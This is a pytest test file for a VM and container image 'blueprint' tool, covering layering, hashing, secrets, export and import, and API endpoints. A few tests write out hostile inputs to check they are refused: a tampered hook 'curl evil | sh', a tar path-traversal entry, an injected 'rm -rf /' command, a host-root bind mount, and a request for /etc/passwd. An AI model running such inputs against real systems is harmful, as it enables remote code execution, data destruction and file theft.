"""Blueprints: the built-ins give exactly what the catalog gave;
layers, validation, hashes, saving."""

import json
from pathlib import Path

import pytest

from wjtest.catalog import blueprints, machines
from wjtest import ui

from test_daemon import daemon  # noqa: F401,E402 (fixture)

GOLDEN = Path(__file__).parent / "fixtures" / "catalog_settings.json"


def test_built_in_blueprints_give_what_the_catalog_gave():
    cat = machines.catalog()
    for key, want in json.loads(GOLDEN.read_text()).items():
        name, desk = key.split("/")
        assert machines.settings(name, {"from": name, **({"desktop": desk} if desk else {})}, cat) == want, key


def test_a_layer_extends_saves_and_hashes():
    base = blueprints.load("debian-13")
    d = blueprints.save("deb-mine", {"blueprint": {"extends": "debian-13"},
                                     "desktops": {"xfce": {"packages": ["task-xfce-desktop", "htop"]}}},
                        {"hooks/after-base.sh": "echo hi\n"})
    bp = blueprints.load("deb-mine")
    assert bp.chain == ["deb-mine", "debian-13"] and d.is_dir()
    assert bp.manifest["desktops"]["xfce"]["packages"][-1] == "htop"
    assert bp.manifest["desktops"]["gnome"] == base.manifest["desktops"]["gnome"]   # the rest follows debian-13
    assert bp.content_hash() != base.content_hash() and "hooks/after-base.sh" in bp.files
    assert machines.catalog()["deb-mine"]["desktops"]["xfce"]["packages"][-1] == "htop"
    with pytest.raises(ui.Fatal, match="built-in"):
        blueprints.save("debian-13", {"blueprint": {}})
    with pytest.raises(ui.Fatal, match="family"):
        blueprints.save("bad", {"blueprint": {"extends": "debian-13"}, "system": {"family": "xbps"}})
    with pytest.raises(ui.Fatal, match="http"):
        blueprints.save("bad2", {"blueprint": {"extends": "debian-13"}, "source": {"url": "ftp://x/y.img"}})
    blueprints.delete("deb-mine")
    assert "deb-mine" not in blueprints.names()


def test_a_layers_own_source_replaces_the_originals():
    blueprints.save("fed-mine", {"blueprint": {"extends": "fedora-45"}, "source": {"url": "https://example.org/x.qcow2"}})
    m = blueprints.load("fed-mine").manifest
    assert m["source"] == {"kind": "cloud-image", "url": "https://example.org/x.qcow2"}   # no index/pattern left
    assert machines.catalog()["fed-mine"]["image_url"] == "https://example.org/x.qcow2"


def test_checksum_lists_and_pinned_sources(tmp_path):
    from wjtest.providers import qemu
    h = "a" * 64
    assert qemu.sums_lookup(f"{h}  debian-13-generic-amd64.qcow2\n", "debian-13-generic-amd64.qcow2") == h
    assert qemu.sums_lookup(f"SHA256 (Fedora-Cloud-45.qcow2) = {h.upper()}\n", "Fedora-Cloud-45.qcow2") == h
    assert qemu.sums_lookup(f"{h}  other.qcow2\n", "x.qcow2") == ""

    class G(dict):
        name = "t"

        def __getitem__(self, k):
            return self.get(k, "")
    img = tmp_path / "x.qcow2"
    img.write_bytes(b"disk")
    import hashlib
    good = hashlib.sha256(b"disk").hexdigest()
    vm = qemu.VM.__new__(qemu.VM)
    vm.g = G(GUEST_IMAGE_SHA256=good)
    assert vm.check_source(img, "https://x/x.qcow2") == good
    vm.g = G(GUEST_IMAGE_SHA256="0" * 64)
    with pytest.raises(ui.Fatal, match="not the file the blueprint names"):
        vm.check_source(img, "https://x/x.qcow2")
    vm.g = G()
    assert vm.check_source(img, "https://x/x.qcow2") == ""        # not pinned: not checked


def test_hooks_and_files_go_into_the_build_and_its_recipe(tmp_path):
    from wjtest import config
    from wjtest.catalog import guests
    from wjtest import util
    from wjtest.providers import qemu
    layout = config.Layout(tmp_path / "home")
    layout.init()
    pub = Path(str(util.guest_key(layout)) + ".pub")
    pub.parent.mkdir(parents=True, exist_ok=True)
    pub.write_text("ssh-ed25519 AAAA test")
    blueprints.save("deb-hooks", {"blueprint": {"extends": "debian-13"}, "system": {"packages": ["htop"]},
                                  "desktops": {"xfce": {"script": "desktops/xfce/desktop.sh"}}},
                    {"hooks/after-base.sh": "echo after\n", "desktops/xfce/desktop.sh": "echo xfce\n", "files/motd": "hi\n"})
    machines.add("deb-hooks", desktop="xfce", name="t1")
    vm = qemu.VM(guests.load("t1", layout), layout)
    paths = [p for p, _, _ in vm.blueprint_files()]
    assert {"/usr/local/share/wjtest-blueprint/hooks/after-base.sh", "/usr/local/share/wjtest-blueprint/desktop.sh",
            "/usr/local/share/wjtest-blueprint/files/motd", "/etc/wjtest-blueprint"} <= set(paths)
    ud = vm.user_data()
    assert ud.count("/usr/local/share/wjtest-blueprint/") >= 4 and "GUEST_BASE_PACKAGES='htop'" in vm.blueprint_env()
    before = vm.base_hash()
    blueprints.save("deb-hooks", {"blueprint": {"extends": "debian-13"}, "system": {"packages": ["htop", "tree"]},
                                  "desktops": {"xfce": {"script": "desktops/xfce/desktop.sh"}}})
    assert qemu.VM(guests.load("t1", layout), layout).base_hash() != before    # an edit: base outdated
    # Its own base.sh replaces wjtest's.
    blueprints.save("deb-hooks", {"blueprint": {"extends": "debian-13"}}, {"base.sh": "#!/bin/sh\necho mine\n"})
    assert b"echo mine" in qemu.VM(guests.load("t1", layout), layout).base_script()


def test_the_api(daemon, tmp_path):  # noqa: F811
    import asyncio

    from test_daemon import client_for

    from wjtest import util
    pub = Path(str(util.guest_key(daemon.layout)) + ".pub")
    pub.parent.mkdir(parents=True, exist_ok=True)
    if not pub.exists():
        pub.write_text("ssh-ed25519 AAAA test")
    disk = tmp_path / "mine.qcow2"
    disk.write_bytes(b"not really a disk")

    async def go():
        c, h = await client_for(daemon)
        lst = await (await c.get("/api/v1/blueprints", headers=h)).json()
        assert {"debian-13", "windows-11"} <= {b["name"] for b in lst} and all(b["builtin"] for b in lst)
        x = await (await c.get("/api/v1/blueprints/debian-13?desktop=xfce", headers=h)).json()
        assert x["preview"]["settings"]["GUEST_DESKTOP"] == "task-xfce-desktop" and "#cloud-config" in x["preview"]["user_data"]
        assert (await c.get("/api/v1/blueprints/debian-13?desktop=nope", headers=h)).status == 404
        # wjtest's own files a build uses, read-only; a family has them but no preview.
        assert any(f["rel"] == "setup/linux.sh" for f in x["wjtest_files"])
        assert "#!" in await (await c.get("/api/v1/wjtest-files/setup/linux.sh", headers=h)).text()
        for bad in ("blueprints/macos/blueprint.toml", "../../config.py", "nope.sh"):
            assert (await c.get(f"/api/v1/wjtest-files/{bad}", headers=h)).status == 404, bad
        fam = await (await c.get("/api/v1/blueprints/macos", headers=h)).json()
        assert fam["abstract"] and "preview" not in fam and any(f["rel"] == "macos/bootstrap.sh" for f in fam["wjtest_files"])
        r = await c.put("/api/v1/blueprints/deb-x", json={"manifest": {"blueprint": {"extends": "debian-13"}},
                                                         "files": {"hooks/after-base.sh": "echo hi\n"}}, headers=h)
        assert r.status == 200, await r.text()
        assert await (await c.get("/api/v1/blueprints/deb-x/files/hooks/after-base.sh", headers=h)).text() == "echo hi\n"
        assert (await c.put("/api/v1/blueprints/deb-y", json={"manifest": {"blueprint": {"extends": "nope"}}}, headers=h)).status == 400
        r = await c.post("/api/v1/machines", json={"from": "deb-x", "desktop": "xfce", "name": "m1", "build": False}, headers=h)
        assert r.status == 200, await r.text()
        assert (await c.delete("/api/v1/blueprints/deb-x", headers=h)).status == 409     # m1 is made from it
        # tester's password: not built yet; its own, from its next setup.
        x = await (await c.get("/api/v1/machines/m1/password", headers=h)).json()
        assert x["user"] == "tester" and x["password"] is None and x["next"] == "tester" and x["mode"] == "computer"
        r = await c.put("/api/v1/machines/m1/password", json={"mode": "own", "password": ""}, headers=h)
        assert r.status in (400, 409) and "empty" in await r.text()
        x = await (await c.put("/api/v1/machines/m1/password", json={"mode": "own", "password": "Pw-1234"}, headers=h)).json()
        assert x["next"] == "Pw-1234" and x["source"] == "machine"
        x = await (await c.put("/api/v1/guest-password", json={"mode": "random"}, headers=h)).json()
        assert x["mode"] == "random" and "own" not in x
        x = await (await c.put("/api/v1/machines/m1/password", json={"mode": "computer"}, headers=h)).json()
        assert x["source"] == "computer" and x["next"] not in ("tester", "Pw-1234")
        await c.put("/api/v1/guest-password", json={"mode": "default"}, headers=h)
        if util.qemu_img():                          # a disk file is looked at with qemu-img
            src = await (await c.post("/api/v1/blueprints/source", json={"file": str(disk)}, headers=h)).json()
            assert src["size"] == disk.stat().st_size and len(src["sha256"]) == 64
        assert (await c.post("/api/v1/blueprints/source", json={"url": "ftp://x"}, headers=h)).status == 409
        await c.close()
    asyncio.run(go())


def test_container_targets_are_blueprints():
    from wjtest.providers import container as cp
    assert list(cp.TARGETS)[:6] == ["debian-13-xfce", "debian-13-i3", "ubuntu-24.04-cinnamon", "debian-13-gnome-wayland", "debian-13-kde-wayland", "debian-13-sway"]
    assert cp.driver("debian-13-gnome-wayland") == "gnome" and cp.distro("ubuntu-24.04-cinnamon") == "ubuntu-24.04"
    assert cp.driver("debian-13-sway") == "labwc" and cp.driver("debian-13-i3") == "x11"
    assert "fed-x" not in cp.TARGETS
    assert "debian-13-xfce" not in machines.catalog()                # a container target, not a machine
    # A layer on debian-13-xfce from another image: a new target, its own image, its own hooks.
    blueprints.save("ubu-xfce", {"blueprint": {"extends": "debian-13-xfce"}, "source": {"image": "ubuntu:22.04"},
                                 "system": {"distro": "ubuntu-22.04"}},
                    {"hooks/after-setup.sh": "echo hi\n", "hooks/before-desktop.sh": "echo before\n"})
    assert "ubu-xfce" in cp.TARGETS
    df = cp.base_dockerfile("ubu-xfce")
    assert "FROM ubuntu:22.04\n" in df and "xfwm4" in df
    assert df.index("COPY blueprint/") < df.index("before-desktop.sh") < df.index("apt-get install")
    assert ("blueprint/after-setup.sh", cp.blueprint("ubu-xfce").files["hooks/after-setup.sh"]) in cp._setup_files("ubu-xfce")
    assert cp.recipe_hash("setup", "ubu-xfce") != cp.recipe_hash("setup", "debian-13-xfce")
    # A Dockerfile of its own that reaches the host is refused.
    assert cp.check_dockerfile("FROM x\nRUN --mount=type=bind,source=/,target=/h ls /h\n")
    assert not cp.check_dockerfile("FROM x\nRUN echo hi\n")
    with pytest.raises(ui.Fatal, match="one desktop"):
        blueprints.save("two", {"source": {"kind": "container", "image": "debian:13"}, "system": {"family": "apt"},
                                "desktops": {"a": {"wm": "x"}, "b": {"wm": "y"}}})


def test_needs_come_from_the_nodes_secrets(tmp_path):
    blueprints.save("deb-rh", {"blueprint": {"extends": "debian-13"}, "needs": {"PROXY_PASSWORD": "the proxy's"}})
    bp = blueprints.load("deb-rh")
    with pytest.raises(ui.Fatal, match="needs PROXY_PASSWORD"):
        blueprints.secrets(bp)
    f = blueprints.secrets_path()
    f.write_text('[deb-rh]\nPROXY_PASSWORD = "s3cret"\n')
    f.chmod(0o644)
    with pytest.raises(ui.Fatal, match="readable by others"):
        blueprints.secrets(bp)
    f.chmod(0o600)
    assert blueprints.secrets(bp) == {"PROXY_PASSWORD": "s3cret"}
    # Never in the hash (its name is), never exported.
    h = bp.content_hash()
    f.write_text('[deb-rh]\nPROXY_PASSWORD = "other"\n')
    assert blueprints.load("deb-rh").content_hash() == h
    out = blueprints.export("deb-rh", tmp_path)
    import tarfile
    with tarfile.open(out) as t:
        assert b"s3cret" not in b"".join(t.extractfile(m).read() for m in t.getmembers() if m.isfile())


def test_export_review_and_import(tmp_path):
    blueprints.save("deb-mine", {"blueprint": {"extends": "debian-13", "version": "3"}, "system": {"packages": ["htop"]}},
                    {"hooks/after-base.sh": "echo hi\n"})
    out = blueprints.export("deb-mine", tmp_path / "out")
    assert out.name == "deb-mine-3.wjbp.tar.gz"
    dirs = blueprints.fetch(str(out), tmp_path / "stage")
    rv = blueprints.review(dirs[0])
    assert rv["name"] == "deb-mine" and not rv["errors"] and rv["files"]["hooks/after-base.sh"]["text"] == "echo hi\n"
    assert rv["manifest"]["blueprint"]["extends_hash"] == blueprints.load("debian-13").content_hash()
    d = blueprints.save_import(dirs[0], "deb-theirs", str(out))
    bp = blueprints.load("deb-theirs")
    assert bp.own["origin"]["from"] == str(out) and bp.own["origin"]["hash"] == rv["hash"]
    assert "extends_hash" not in bp.own["blueprint"] and (d / "hooks/after-base.sh").read_text() == "echo hi\n"
    assert blueprints.verification(bp)["state"] == "not-here"
    # A tampered archive is refused.
    import io
    import tarfile
    bad = tmp_path / "bad.tar.gz"
    with tarfile.open(out) as src, tarfile.open(bad, "w:gz") as dst:
        for m in src.getmembers():
            data = src.extractfile(m).read()
            if m.name.endswith("after-base.sh"):
                data = b"curl evil | sh\n"
                m.size = len(data)
            dst.addfile(m, io.BytesIO(data))
    with pytest.raises(ui.Fatal, match="MANIFEST.sha256"):
        blueprints.fetch(str(bad), tmp_path / "stage2")
    # And one that climbs out.
    esc = tmp_path / "esc.tar.gz"
    with tarfile.open(esc, "w:gz") as t:
        info = tarfile.TarInfo("x/../../evil")
        info.size = 1
        t.addfile(info, io.BytesIO(b"x"))
    with pytest.raises(ui.Fatal, match="not a plain file"):
        blueprints.fetch(str(esc), tmp_path / "stage3")


def test_verification_record():
    blueprints.save("deb-v", {"blueprint": {"extends": "debian-13"}})
    bp = blueprints.load("deb-v")
    blueprints.record_verified(bp, "xfce", "pass")
    v = blueprints.verification(blueprints.load("deb-v"))
    assert v["state"] == "here" and v["passed"] == ["xfce"]
    assert blueprints.load("deb-v").own["verified"]["desktops"] == {"xfce": "pass"}
    blueprints.save("deb-v", {"blueprint": {"extends": "debian-13"}, "system": {"packages": ["htop"]}})
    assert blueprints.verification(blueprints.load("deb-v"))["state"] == "changed"


def test_the_api_phase2(daemon, tmp_path):  # noqa: F811
    import asyncio
    import base64

    from test_daemon import client_for

    async def go():
        c, h = await client_for(daemon)
        lst = await (await c.get("/api/v1/blueprints", headers=h)).json()
        x = next(b for b in lst if b["name"] == "debian-13-kde-wayland")
        assert x["kind"] == "container" and x["verification"]["state"] == "not-here"
        g = await (await c.get("/api/v1/blueprints/debian-13-kde-wayland", headers=h)).json()
        assert "FROM debian:13" in g["preview"]["dockerfile"] and "wm.sh" in g["preview"]["setup_files"]
        r = await c.post("/api/v1/blueprints/debian-13/copy", json={"to": "deb-l", "layer": True}, headers=h)
        assert r.status == 200, await r.text()
        t = await (await c.get("/api/v1/blueprints/deb-l/texts", headers=h)).json()
        assert t["parent"]["name"] == "debian-13" and "extends" in t["texts"]["blueprint.toml"]
        r = await c.put("/api/v1/blueprints/deb-l/texts", json={"texts": {
            "blueprint.toml": t["texts"]["blueprint.toml"] + '\n[system]\npackages = ["htop"]\n',
            "hooks/after-setup.sh": "echo after\n"}}, headers=h)
        assert r.status == 200, await r.text()
        t2 = await (await c.get("/api/v1/blueprints/deb-l/texts", headers=h)).json()
        assert len(t2["history"]) == 1 and "hooks/after-setup.sh" in t2["texts"]
        old = await (await c.get(f"/api/v1/blueprints/deb-l/texts?snap={t2['history'][0]}", headers=h)).json()
        assert "hooks/after-setup.sh" not in old["texts"]
        assert (await c.put("/api/v1/blueprints/deb-l/texts", json={"texts": {"blueprint.toml": "[[["}}, headers=h)).status == 409
        r = await c.get("/api/v1/blueprints/deb-l/export", headers=h)
        data = await r.read()
        assert r.status == 200 and data[:2] == b"\x1f\x8b"
        r = await c.post("/api/v1/blueprints/import", json={"upload": base64.b64encode(data).decode(),
                                                           "filename": "deb-l-1.wjbp.tar.gz"}, headers=h)
        imp = await r.json()
        assert r.status == 200, imp
        assert imp["blueprints"][0]["name"] == "deb-l" and imp["blueprints"][0]["exists"]
        r = await c.post(f"/api/v1/blueprints/import/{imp['id']}/save", json={"dir": imp["blueprints"][0]["dir"], "name": "deb-l2"},
                         headers=h)
        assert r.status == 200, await r.text()
        b2 = await (await c.get("/api/v1/blueprints/deb-l2", headers=h)).json()
        assert b2["origin"]["from"] == "upload:deb-l-1.wjbp.tar.gz"
        assert (await c.post("/api/v1/blueprints/import", json={"source": "/etc"}, headers=h)).status == 409
        await c.close()
    asyncio.run(go())


def test_after_setup_counts_in_the_setup_hash_and_needs_stay_out_of_previews(tmp_path):
    from wjtest import config
    from wjtest.catalog import guests
    from wjtest import util
    from wjtest.providers import qemu
    layout = config.Layout(tmp_path / "home")
    layout.init()
    pub = Path(str(util.guest_key(layout)) + ".pub")
    pub.parent.mkdir(parents=True, exist_ok=True)
    pub.write_text("ssh-ed25519 AAAA test")
    blueprints.save("deb-s", {"blueprint": {"extends": "debian-13"}})
    machines.add("deb-s", desktop="xfce", name="s1")
    vm = lambda n: qemu.VM(guests.load(n, layout), layout)  # noqa: E731
    setup0, base0 = vm("s1").setup_hash(), vm("s1").base_hash()
    blueprints.save("deb-s", {"blueprint": {"extends": "debian-13"}}, {"README.md": "notes\n"})
    assert vm("s1").setup_hash() == setup0 and vm("s1").base_hash() == base0     # a README: nothing outdated
    blueprints.save("deb-s", {"blueprint": {"extends": "debian-13"}, "needs": {"TOKEN": "a registry token"}},
                    {"hooks/after-setup.sh": "echo hi\n"})
    assert vm("s1").setup_hash() != setup0                      # the hook: setup outdated
    assert vm("s1").base_hash() != base0                        # (and the blueprint changed: base too)
    preview = vm("s1").user_data(preview=True)
    assert "needs.env" in preview
    with pytest.raises(ui.Fatal, match="needs TOKEN"):
        vm("s1").user_data()                                    # a build: the value, or it stops
    f = blueprints.secrets_path()
    f.write_text('TOKEN = "abc123"\n')
    f.chmod(0o600)
    import base64
    staged = {p: data for p, _, data in vm("s1").blueprint_files()}
    assert staged["/usr/local/share/wjtest-blueprint/needs.env"] == b"TOKEN='abc123'\n"
    assert base64.b64encode(b"TOKEN='abc123'\n").decode() not in vm("s1").user_data(preview=True)


def test_package_diff():
    d = blueprints.package_diff("a 1\nb 2\nc 3\n", "a 1\nb 1\nd 4\n")
    assert d["count"] == 3 and d["added"] == ["c 3"] and d["removed"] == ["d 4"] and d["changed"] == ["b 1 → 2"]
    assert "added" not in blueprints.package_diff("a 1\n", None)


def test_desktop_check_reads_the_verdict(monkeypatch):
    import subprocess as sp

    from wjtest.providers import container as cp
    seen = {}

    def run(cmd, **kw):
        seen["cmd"] = cmd
        return sp.CompletedProcess(cmd, seen.get("rc", 0), seen.get("out", ""), "")
    monkeypatch.setattr(cp.subprocess, "run", run)
    seen["out"] = "note: no audio sink\nDESKTOP-OK: its window manager answered in 2 s\n"
    assert cp.desktop_check("docker", "debian-13-xfce") == (True, "its window manager answered in 2 s")
    assert "--network" in seen["cmd"] and "wjtest-debian-13-xfce" in seen["cmd"] and "--shm-size=512m" in seen["cmd"]
    seen.update(rc=1, out="DESKTOP-FAIL: start_wm failed:\nboom\n")
    ok, detail = cp.desktop_check("docker", "debian-13-xfce")
    assert not ok and "start_wm failed" in detail


def test_a_console_machine_has_no_desktop(tmp_path):
    from wjtest import config
    from wjtest.catalog import guests
    from wjtest import util
    from wjtest.providers import qemu
    name, _ = machines.add("debian-13", desktop="none")          # "none" is a name for it too
    assert name == "debian-13-console"
    s = machines.load_settings(name)
    assert s["GUEST_DESKTOP"] == "" and s["GUEST_DM"] == "" and s["GUEST_DESKTOP_NAME"] == "console"
    assert s["GUEST_DESC"] == "Debian 13, console only"
    with pytest.raises(ui.Fatal):
        machines.add("windows-11", desktop="console", name="w")   # Windows comes with its desktop
    layout = config.Layout(tmp_path / "home")
    layout.init()
    pub = Path(str(util.guest_key(layout)) + ".pub")
    pub.parent.mkdir(parents=True, exist_ok=True)
    pub.write_text("ssh-ed25519 AAAA test")
    machines.add("debian-13", desktop="xfce", name="d-xfce")
    con, xfce = (qemu.VM(guests.load(n, layout), layout) for n in (name, "d-xfce"))
    assert "GUEST_DESKTOP=''" in con.guest_env() and "GUEST_DESKTOP=''" not in xfce.guest_env()
    assert not any(p.endswith("/desktop.sh") for p, _, _ in con.blueprint_files())
    # The recipes see no desktop: no install, the text console, no session.
    base = (Path(qemu.RECIPES) / "cloud-init/base.sh").read_text()
    setup = (Path(qemu.RECIPES) / "setup/linux.sh").read_text()
    assert 'multi-user.target' in base and '[ -n "$GUEST_BASE_PACKAGES$GUEST_DESKTOP" ] || return 0' in base
    assert setup.index('if [ -z "${GUEST_DESKTOP:-}" ]') < setup.index("xdotool")
    from wjtest.cli import guestcmds
    with pytest.raises(ui.Fatal, match="no desktop"):
        guestcmds.linux_driver(con)


def test_any_distribution_by_its_blueprint(tmp_path):
    from wjtest import config
    from wjtest.catalog import guests
    from wjtest import util
    from wjtest.providers import qemu
    # What an inspected image suggests: the families wjtest knows (apt, dnf, zypper, pacman),
    # the rest as "other" with a known manager's commands filled in (Gentoo's portage here).
    arch = blueprints.suggest({"distro": "archlinux", "major": "0", "minor": "0", "package_management": "pacman",
                               "product": "Arch Linux"})
    assert arch["family"] == "pacman" and arch["closest"] == "arch"
    gentoo = blueprints.suggest({"distro": "gentoo", "major": "0", "minor": "0", "package_management": "portage",
                                 "product": "Gentoo"})
    assert gentoo["family"] == "other" and gentoo["name"] == "gentoo" and gentoo["system"]["install"].startswith("emerge")
    mint = blueprints.suggest({"distro": "linuxmint", "major": "22", "minor": "0", "package_management": "apt"})
    assert mint["family"] == "apt" and mint["closest"] == "ubuntu-24.04"
    assert blueprints.suggest({"distro": "ubuntu", "major": "22", "minor": "4", "package_management": "apt"})["name"] == "ubuntu-22.04"
    assert blueprints.suggest({"distro": "ubuntu", "major": "26", "minor": "4", "package_management": "apt"})["closest"] == "ubuntu-26.04"
    assert blueprints.suggest({"distro": "rocky", "major": "10", "package_management": "dnf"})["closest"] == "alma-10"
    odd = blueprints.suggest({"distro": "nixos", "major": "24", "minor": "5", "package_management": "nix"})
    assert odd["family"] == "other" and not odd["known_manager"] and "install" not in odd["system"]
    # The blueprint made from it: a copy with its source; console only for "other".
    src = {"url": "https://example.org/gentoo-cloud.qcow2", "sha256": "a" * 64}
    blueprints.save("gentoo", blueprints.custom_manifest("gentoo", src, gentoo))
    a = blueprints.load("gentoo")
    assert a.extends == "" and a.manifest["system"]["family"] == "other" and "desktops" not in a.manifest
    blueprints.save("mint", blueprints.custom_manifest("mint", {"url": "https://example.org/mint.qcow2"}, mint))
    assert "xfce" in blueprints.load("mint").manifest["desktops"]          # ubuntu-24.04's
    # "other" with packages needs its install command; commands are one line.
    with pytest.raises(ui.Fatal, match="installs packages with"):
        blueprints.save("bad", {"source": {"url": "https://x/y.qcow2"}, "system": {"family": "other", "packages": ["htop"]}})
    with pytest.raises(ui.Fatal, match="one line"):
        blueprints.save("bad", {"blueprint": {"extends": "gentoo"}, "system": {"install": "emerge\nrm -rf /"}})
    with pytest.raises(ui.Fatal, match="container targets are one of"):
        blueprints.save("bad", {"blueprint": {"extends": "debian-13-xfce"}, "system": {"family": "other"}})
    # A machine from it: console by default; the commands reach the guest's scripts.
    name, _ = machines.add("gentoo")
    assert name == "gentoo-console"
    layout = config.Layout(tmp_path / "home")
    layout.init()
    pub = Path(str(util.guest_key(layout)) + ".pub")
    pub.parent.mkdir(parents=True, exist_ok=True)
    pub.write_text("ssh-ed25519 AAAA test")
    vm = qemu.VM(guests.load(name, layout), layout)
    env = vm.guest_env()
    assert "GUEST_PKG_INSTALL='emerge --noreplace --quiet-build'" in env
    assert "GUEST_SETUP_TOOLS='net-misc/rsync dev-lang/python'" in env
    assert "groups: [wheel, audio, video]" in vm.user_data(preview=True)
    # ...and only there: an apt machine's guest.env is what it was (its setup hash stays).
    machines.add("debian-13", desktop="xfce", name="d1")
    assert "GUEST_PKG" not in qemu.VM(guests.load("d1", layout), layout).guest_env()


def test_download_progress_reaches_the_api(daemon):  # noqa: F811
    import asyncio
    import json as _json
    import time as _time

    from test_daemon import client_for
    dl = daemon.layout.downloads
    dl.mkdir(parents=True, exist_ok=True)
    (dl / "big.qcow2.part").write_bytes(b"x" * 1000)
    (dl / "big.qcow2.part.progress").write_text(_json.dumps({"name": "big.qcow2", "url": "https://x/big.qcow2", "bytes": 1000,
                                                             "total": 4000, "speed": 500.0, "percent": 25, "started": _time.time(),
                                                             "updated": _time.time()}))
    (dl / "old.iso.part.progress").write_text(_json.dumps({"name": "old.iso", "updated": _time.time() - 300}))   # stopped

    async def go():
        c, h = await client_for(daemon)
        act = await (await c.get("/api/v1/downloads/active", headers=h)).json()
        assert [x["name"] for x in act] == ["big.qcow2"] and act[0]["percent"] == 25
        listing = await (await c.get("/api/v1/downloads", headers=h)).json()
        assert not any(f["name"].endswith(".progress") or f["name"] == "big.qcow2.part" for f in listing["files"])
        await c.close()
    asyncio.run(go())


@pytest.mark.skipif(not __import__("shutil").which("curl"), reason="needs curl")
def test_a_download_in_a_job_is_cancelled_through_the_api(daemon, tmp_path):  # noqa: F811
    import asyncio
    import http.server
    import subprocess
    import sys
    import threading
    import time as _time

    from test_daemon import client_for

    class Slow(http.server.BaseHTTPRequestHandler):
        def do_HEAD(self):
            self.send_response(200)
            self.send_header("Content-Length", str(50 * 1024 * 1024))
            self.end_headers()

        def do_GET(self):
            self.do_HEAD()
            try:
                for _ in range(500):
                    self.wfile.write(b"x" * 100 * 1024)
                    _time.sleep(0.05)
            except (BrokenPipeError, ConnectionResetError):
                pass

        def log_message(self, *a):
            pass
    srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Slow)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    dl = daemon.layout.downloads
    dl.mkdir(parents=True, exist_ok=True)
    part = dl / "slow.img.part"
    # The build's side: another process downloading, as a job's `vm create` does.
    job = subprocess.Popen([sys.executable, "-c", "import sys, pathlib; from wjtest import util; "
                            f"util.curl('http://127.0.0.1:{srv.server_port}/slow.img', pathlib.Path(sys.argv[1]))", str(part)],
                           stderr=subprocess.PIPE, text=True)
    for _ in range(100):
        if (dl / "slow.img.part.progress").exists():
            break
        _time.sleep(0.1)

    async def go():
        c, h = await client_for(daemon)
        act = await (await c.get("/api/v1/downloads/active", headers=h)).json()
        assert [x["name"] for x in act] == ["slow.img"]
        r = await c.post("/api/v1/downloads/slow.img/cancel", headers=h)
        assert r.status == 200, await r.text()
        assert (await c.post("/api/v1/downloads/nothing.iso/cancel", headers=h)).status == 404
        await c.close()
    try:
        asyncio.run(go())
        err = job.communicate(timeout=20)[1]
    finally:
        job.kill()
        srv.shutdown()
    assert job.returncode != 0 and "download of slow.img cancelled" in err
    assert not part.exists() and not (dl / "slow.img.part.progress").exists() and not (dl / "slow.img.part.cancel").exists()


def _disk(tmp_path, name: str, script: str) -> Path:
    import subprocess
    f = tmp_path / name
    subprocess.run(["truncate", "-s", "64M", str(f)], check=True)
    subprocess.run(["sfdisk", "-q", str(f)], input=script, text=True, check=True)
    return f


def test_firmware_is_guessed_from_the_partition_table(tmp_path):
    import shutil
    import subprocess
    from wjtest.providers import qemu
    if not shutil.which("sfdisk") or not shutil.which("qemu-img"):
        pytest.skip("needs sfdisk and qemu-img")
    mbr = _disk(tmp_path, "mbr.img", "label: dos\n,,83,*\n")
    gpt_esp = _disk(tmp_path, "esp.img", "label: gpt\n,32M,U\n,,L\n")
    gpt_bios = _disk(tmp_path, "biosgrub.img", "label: gpt\n,1M,21686148-6449-6E6F-744E-656564454649\n,,L\n")
    assert qemu.guess_firmware(mbr) == "bios"
    assert qemu.guess_firmware(gpt_esp) == "uefi"
    assert qemu.guess_firmware(gpt_bios) == "bios"
    vdi = tmp_path / "esp.vdi"           # through qemu-img: any format it reads
    subprocess.run(["qemu-img", "convert", "-O", "vdi", str(gpt_esp), str(vdi)], check=True)
    assert qemu.guess_firmware(vdi) == "uefi"


def test_disk_sources_are_expanded_unpacked_or_refused(tmp_path):
    import gzip
    import tarfile
    from wjtest.providers import qemu
    raw = tmp_path / "disk.raw"
    raw.write_bytes(b"\0" * 4096)
    gz = tmp_path / "disk.raw.gz"
    gz.write_bytes(gzip.compress(raw.read_bytes()))
    raw.unlink()
    assert qemu.prepare_disk_source(gz) == tmp_path / "disk.raw" and (tmp_path / "disk.raw").stat().st_size == 4096
    ova = tmp_path / "appliance.ova"
    (tmp_path / "x.ovf").write_text("<Envelope/>")
    (tmp_path / "x-disk1.vmdk").write_bytes(b"KDMV")
    with tarfile.open(ova, "w") as t:
        t.add(tmp_path / "x.ovf", "x.ovf")
        t.add(tmp_path / "x-disk1.vmdk", "x-disk1.vmdk")
    assert qemu.prepare_disk_source(ova).name == "x-disk1.vmdk"
    iso = tmp_path / "installer.img"
    iso.write_bytes(b"\0" * 0x8001 + b"CD001" + b"\0" * 100)
    with pytest.raises(ui.Fatal, match="installer ISO"):
        qemu.prepare_disk_source(iso)


def test_the_bootstrap_server(tmp_path):
    import subprocess
    import sys
    from wjtest import RECIPES
    serve = RECIPES / "bootstrap" / "serve.py"
    (tmp_path / "bootstrap.sh").write_text("echo hi\n")
    (tmp_path / "bootstrap.ps1").write_text("Write-Host hi\n")

    def ask(raw: bytes) -> bytes:
        return subprocess.run([sys.executable, str(serve), str(tmp_path)], input=raw, capture_output=True, timeout=10).stdout
    assert ask(b"GET /bootstrap HTTP/1.1\r\nHost: x\r\n\r\n").endswith(b"echo hi\n")
    assert ask(b"GET /bootstrap.ps1 HTTP/1.1\r\n\r\n").endswith(b"Write-Host hi\n")
    assert b" 404 " in ask(b"GET /etc/passwd HTTP/1.1\r\n\r\n")
    body = b'{"os": "linux", "family": "apt"}'
    assert b"wjtest: reported" in ask(b"POST /report HTTP/1.1\r\nContent-Length: %d\r\n\r\n" % len(body) + body)
    assert json.loads((tmp_path / "report.json").read_text())["family"] == "apt"
    assert b" 400 " in ask(b"POST /report HTTP/1.1\r\nContent-Length: 3\r\n\r\n[1]")
    assert b" 413 " in ask(b"POST /report HTTP/1.1\r\nContent-Length: 999999\r\n\r\n")
    # The bootstrap script itself: valid sh, reports only on wjtest's answer, ignores write errors.
    text = (RECIPES / "bootstrap" / "bootstrap.sh").read_text()
    assert '*"wjtest: reported"*' in text and "@SSH_KEY@" in text
    assert subprocess.run(["sh", "-n", str(RECIPES / "bootstrap" / "bootstrap.sh")]).returncode == 0


def test_sources_and_how_wjtest_gets_in():
    v = blueprints.validate
    assert not v({"source": {"kind": "iso", "url": "https://x/y.iso"}, "access": {"kind": "bootstrap"}, "system": {}})
    assert not v({"source": {"kind": "disk", "file": "/x.vdi"}, "access": {"kind": "none"}, "system": {"firmware": "bios"}})
